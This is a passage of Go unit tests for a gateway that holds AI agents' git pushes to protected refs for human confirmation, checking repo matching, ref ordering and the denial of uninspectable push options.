	pol, err := EffectivePolicy(cur.Config, cur.Ceiling, cur.Constraints)
	require.NoError(t, err)
	require.Equal(t, []string{"refs/heads/main", "refs/tags/**"}, scopedConfirmPatterns(&snap.Grants[0], pol, snap, "acme/api"))
}

func TestGateUngatedOnlyGrantHeldByGitGatedRepos(t *testing.T) {
	// The agent is granted only an ungated resource; the snapshot lists
	// the gate of another resource for the same repo, spelled with a
	// different case, a trailing slash and a .git repo.
	conf := &fakeConf{check: &confirmation.CheckResult{Mode: "pending", ConfirmationID: "c-1"}}
	h := newGateHarness(t, conf)
	cur := h.grant(`{"repos_allow":["acme/*"],"allow_push":true}`)
	req := streamReq("agent-1", cur, "acme/api.git/git-receive-pack")
	req.Agent.Snapshot = &policy.Snapshot{AgentID: "agent-1", Grants: []policy.Grant{*cur},
		GitGatedRepos: json.RawMessage(fmt.Sprintf(`[{"base_url":%q,"repos":["ACME/api.git"],"push_refs_confirm":["refs/heads/main"]}]`,
			strings.ToUpper(h.up.URL[:7])+h.up.URL[7:]+"/"))}
	req.Payload = []byte(mainPush("report-status"))
	_, res, err := serve(t, h.d, req, http.MethodPost, "http://g/x")
	require.NoError(t, err)
	require.Equal(t, gatePending, res.Gate)
	require.Equal(t, []string{"refs/heads/main"}, res.MatchedPatterns)
	require.Zero(t, h.hits.Load())
	require.Zero(t, h.creds.calls.Load())
	require.Equal(t, int64(1), conf.checks.Load())
}

func TestGateGitGatedReposForOtherRepoIsUnchanged(t *testing.T) {
	// An entry for another repo leaves the push exactly as without it.
	conf := &fakeConf{}
	h := newGateHarness(t, conf)
	cur := h.grant(`{"repos_allow":["acme/*"],"allow_push":true}`)
	req := streamReq("agent-1", cur, "acme/api.git/git-receive-pack")
	req.Agent.Snapshot = &policy.Snapshot{AgentID: "agent-1", Grants: []policy.Grant{*cur},
		GitGatedRepos: json.RawMessage(fmt.Sprintf(`[{"base_url":%q,"repos":["acme/web"],"push_refs_confirm":["refs/heads/main"]}]`, h.up.URL))}
	req.Payload = []byte(mainPush("report-status"))
	_, res, err := serve(t, h.d, req, http.MethodPost, "http://g/x")
	require.NoError(t, err)
	require.Empty(t, res.Gate)
	require.Equal(t, []string{"refs/heads/main"}, res.RefsAdvanced)
	require.Zero(t, conf.checks.Load())
}

// gatedCommands (split out of pushDisplay for S-422) keeps only gated
// commands, riskiest first, and counts kinds per matched pattern.
func TestGatedCommandsOrderAndCounts(t *testing.T) {
	cmds := []pushCommand{
		{Ref: "refs/heads/release/b", Old: sha40b, New: sha40c}, // update, wildcard
		{Ref: "refs/heads/feature", Old: sha40b, New: sha40c},   // not gated
		{Ref: "refs/heads/release/a", Old: zero40, New: sha40},  // create, wildcard
		{Ref: "refs/heads/release/c", Old: sha40b, New: zero40}, // delete, wildcard
		{Ref: "refs/heads/main", Old: zero40, New: sha40},       // create, exact
	}
	perCmd := [][]string{
		{"refs/heads/release/*"},
		nil,
		{"refs/heads/release/*"},
		{"refs/heads/release/*"},
		{"refs/heads/main"},
	}
	refs, counts := gatedCommands(cmds, perCmd)
	var order []string
	for _, g := range refs {
		order = append(order, g.c.Ref)
	}
	require.Equal(t, []string{
		"refs/heads/main", "refs/heads/release/c", "refs/heads/release/b", "refs/heads/release/a",
	}, order)
	require.True(t, refs[0].exact)
	require.False(t, refs[1].exact)
	require.Equal(t, map[string]map[string]int{
		"refs/heads/release/*": {"update": 1, "create": 1, "delete": 1},
		"refs/heads/main":      {"create": 1},
	}, counts)

	require.Equal(t, []string{
		`acme/api via "github-acme":`,
		"matched refs/heads/main: 1 create",
		"matched refs/heads/release/*: 1 delete, 1 update, 1 create",
	}, patternLines("acme/api", "github-acme", counts))
}

// gatedPushOptions (split out of gatePush for S-422): options announced
// in a body the gate cannot inspect are a denial; none announced is no
// options.
func TestGatedPushOptionsWithoutInspectableBody(t *testing.T) {
	plain := &streamCall{commands: []pushCommand{{Ref: "refs/heads/main", Caps: "report-status"}}}
	opts, err := gatedPushOptions(plain)
	require.NoError(t, err)
	require.Nil(t, opts)

	announced := &streamCall{commands: []pushCommand{{Ref: "refs/heads/main", Caps: "report-status push-options"}}}
	_, err = gatedPushOptions(announced)
	var denied *drivers.DeniedError
	require.ErrorAs(t, err, &denied)
	require.Equal(t, "push_body_uninspectable", denied.Reason)
}

func TestPushRefsLine(t *testing.T) {
	require.Equal(t, "skquad: push to refs/heads/main, refs/tags/v1 on acme/api",
		pushRefsLine("acme/api", []string{"refs/heads/main", "refs/tags/v1"}))
}
